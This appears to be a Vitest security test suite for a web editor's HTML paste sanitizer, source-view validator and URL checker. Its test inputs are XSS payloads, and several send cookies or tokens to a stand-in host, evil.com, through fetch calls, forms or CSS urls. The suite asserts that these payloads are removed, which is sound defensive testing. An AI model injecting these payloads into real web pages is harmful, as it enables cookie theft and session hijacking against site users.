import { describe, it, expect } from "vitest";
import { sanitizePastedHtml, isSafeUrl } from "@/lib/editor/paste-sanitizer";
import { validateAndSanitizeSourceHtml } from "@/lib/editor/html-source-validator";

describe("Step 160: Editor XSS Fuzz Suite & Sanitization Verification", () => {
  describe("Class A: Direct and Obfuscated Script Tag Attacks", () => {
    const scriptVectors = [
      `<script>alert('xss')</script>`,
      `<sCrIpt>alert(1)</ScRiPt>`,
      `<SCRIPT SRC="https://evil.com/payload.js"></SCRIPT>`,
      `<<SCRIPT>alert("XSS");//<</SCRIPT>`,
      `<script/xss src="https://evil.com/x.js"></script>`,
      `<script\x20type="text/javascript">javascript:alert(1);</script>`,
      `<script\x3Ealert(1)</script>`,
      `<!--<script>alert(1)</script>-->Legit text`,
      `<p>Intro<script type="module">import('https://evil.com/x.js')</script>Outro</p>`,
      `<scr<script>ipt>alert(1)</scr</script>ipt>`,
    ];

    it.each(scriptVectors)("strips script attack vector: %s", (vector) => {
      const output = sanitizePastedHtml(vector);
      expect(output.toLowerCase()).not.toContain("<script");
      expect(output.toLowerCase()).not.toContain("</script>");
      expect(output).not.toContain("alert(");
      expect(output).not.toContain("evil.com");
    });
  });

  describe("Class B: Event Handler Smuggling", () => {
    const eventHandlerVectors = [
      `<img src="invalid" onerror="alert(document.cookie)" />`,
      `<svg onload="fetch('https://evil.com/'+document.cookie)" />`,
      `<body onload="alert(1)">`,
      `<input onfocus="alert(1)" autofocus />`,
      `<a href="#" onmouseover="alert('hover')">Click</a>`,
      `<details open ontoggle="alert('toggle')">Summary</details>`,
      `<p onanimationstart="alert('anim')">Animated</p>`,
      `<img src=x onerror=alert(1)>`,
      `<img src="valid.jpg" alt="pic" ONERROR="alert(1)" />`,
      `<span onpointerover="alert(1)">hover me</span>`,
    ];

    it.each(eventHandlerVectors)("strips event handler vector: %s", (vector) => {
      const output = sanitizePastedHtml(vector);
      expect(output).not.toMatch(/on[a-z]+\s*=/i);
      expect(output).not.toContain("document.cookie");
      expect(output).not.toContain("alert(");
    });
  });

  describe("Class C: Protocol Smuggling in href and src Attributes", () => {
    const protocolVectors = [
      `<a href="javascript:alert(1)">Dangerous Link</a>`,
      `<a href="   JaVaScRiPt:alert(document.cookie)  ">Click</a>`,
      `<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Data URI</a>`,
      `<a href="data:image/svg+xml;utf8,<svg onload=alert(1)>">SVG Data</a>`,
      `<a href="vbscript:msgbox(1)">VBScript Link</a>`,
      `<a href="jav&#x09;ascript:alert('XSS')">Entity Protocol</a>`,
      `<a href="&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)">Entities</a>`,
      `<img src="javascript:alert(1)" />`,
      `<img src="data:text/html,<script>alert(1)</script>" />`,
    ];

    it.each(protocolVectors)("blocks dangerous protocols: %s", (vector) => {
      const output = sanitizePastedHtml(vector);
      expect(output.toLowerCase()).not.toContain("javascript:");
      expect(output.toLowerCase()).not.toContain("data:text/html");
      expect(output.toLowerCase()).not.toContain("vbscript:");
      expect(output).not.toContain("href=\"javascript");
    });
  });

  describe("Class D: Dangerous Container Tags & Hijacking Elements", () => {
    const dangerousTags = [
      `<div>Safe</div><iframe src="https://evil.com/phish"></iframe>`,
      `<object data="https://evil.com/exploit.swf"></object>`,
      `<embed src="https://evil.com/exploit.pdf" />`,
      `<form action="https://evil.com/steal" method="POST"><input name="pass" /><button>Submit</button></form>`,
      `<meta http-equiv="refresh" content="0;url=https://evil.com" />`,
      `<portal src="https://evil.com" />`,
      `<base href="https://evil.com" />`,
      `<applet code="Malicious.class"></applet>`,
      `<math><mtext><mglyph src="https://evil.com" /></mtext></math>`,
    ];

    it.each(dangerousTags)("strips dangerous container tags: %s", (vector) => {
      const output = sanitizePastedHtml(vector);
      expect(output).not.toContain("<iframe");
      expect(output).not.toContain("<object");
      expect(output).not.toContain("<embed");
      expect(output).not.toContain("<form");
      expect(output).not.toContain("<meta");
      expect(output).not.toContain("<portal");
      expect(output).not.toContain("<base");
      expect(output).not.toContain("<applet");
    });
  });

  describe("Class E: CSS & Inline Style Exfiltration", () => {
    const styleVectors = [
      `<style>body { background: url('https://evil.com/log'); }</style><p>Text</p>`,
      `<p style="background-image: url('https://evil.com/exfil?token=123');">Styled</p>`,
      `<div style="position:fixed;top:0;left:0;width:100vw;height:100vh;z-index:9999;background:red;">Clickjack</div>`,
      `<span style="behavior: url('evil.htc');">HTC exploit</span>`,
      `<p style="font-family: 'xss', url('https://evil.com/font');">Exfil</p>`,
    ];

    it.each(styleVectors)("strips style tags and style attributes: %s", (vector) => {
      const output = sanitizePastedHtml(vector);
      expect(output).not.toContain("<style");
      expect(output).not.toContain("style=");
      expect(output).not.toContain("evil.com");
    });
  });

  describe("Class F: HTML Source View Validation & Round-Trip", () => {
    it("accepts valid semantic HTML with tags closed correctly", () => {
      const source = `<h2>Clinical Services</h2><p>Our team offers <strong>medical aesthetics</strong>.</p><blockquote>Quality first</blockquote>`;
      const result = validateAndSanitizeSourceHtml(source);

      expect(result.valid).toBe(true);
      expect(result.errors).toHaveLength(0);
      expect(result.sanitizedHtml).toContain("<h2>Clinical Services</h2>");
      expect(result.sanitizedHtml).toContain("<strong>medical aesthetics</strong>");
    });

    it("rejects forbidden tags in source view with descriptive error reasons", () => {
      const source = `<p>Test</p><script>alert('xss')</script><iframe src="https://evil.com"></iframe>`;
      const result = validateAndSanitizeSourceHtml(source);

      expect(result.valid).toBe(false);
      expect(result.errors.length).toBeGreaterThanOrEqual(2);
      expect(result.errors.some((e) => e.includes("<script>"))).toBe(true);
      expect(result.errors.some((e) => e.includes("<iframe>"))).toBe(true);
    });

    it("rejects event handlers in source view with clear reason", () => {
      const source = `<p onclick="doBadThing()">Click me</p>`;
      const result = validateAndSanitizeSourceHtml(source);

      expect(result.valid).toBe(false);
      expect(result.errors.some((e) => e.includes("Inline event handlers"))).toBe(true);
    });

    it("flags unclosed or mismatched container tags", () => {
      const source = `<div><p>Unclosed paragraph</div>`;
      const result = validateAndSanitizeSourceHtml(source);

      expect(result.valid).toBe(false);
      expect(result.errors.length).toBeGreaterThanOrEqual(1);
    });
  });

  describe("Class G: URL Protocol Safety Helper", () => {
    it("approves secure external and internal URLs", () => {
      expect(isSafeUrl("https://example.com/article")).toBe(true);
      expect(isSafeUrl("http://localhost:3000/docs")).toBe(true);
      expect(isSafeUrl("/u/my-clinic/book")).toBe(true);
      expect(isSafeUrl("#section-pricing")).toBe(true);
      expect(isSafeUrl("mailto:support@qubickle.com")).toBe(true);
      expect(isSafeUrl("tel:+1234567890")).toBe(true);
    });

    it("strictly rejects harmful and executable URL schemes", () => {
      expect(isSafeUrl("javascript:alert(1)")).toBe(false);
      expect(isSafeUrl("JAVASCRIPT:void(0)")).toBe(false);
      expect(isSafeUrl("data:text/html;base64,abc")).toBe(false);
      expect(isSafeUrl("vbscript:msgbox(1)")).toBe(false);
      expect(isSafeUrl("file:///etc/passwd")).toBe(false);
    });
  });
});
